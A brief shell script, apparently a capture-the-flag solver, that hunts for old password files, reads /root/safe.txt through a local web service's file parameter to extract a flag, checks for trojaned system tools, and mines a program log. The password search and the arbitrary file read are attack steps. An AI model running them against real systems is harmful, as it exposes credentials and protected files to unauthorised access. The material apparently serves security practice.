echo "pieces=b"
echo "secret=$(runuser -u mia -- grep -ril password /opt /srv /etc/lantern 2>/dev/null | grep 'old-\|before-')"
echo "inside=$(runuser -u mia -- curl -s 'http://127.0.0.1:9090/show?file=/root/safe.txt' | grep -o 'FLAG{.*}')"
for t in ps df id ss; do [ -e /srv/tools/$t ] && echo "trap=$t"; done
echo "looker=$(cut -d' ' -f2,5 /var/log/lantern/programs.log | sort -u | cut -d' ' -f1 | uniq -c | sort -n | tail -1 | awk '{print $2}')"
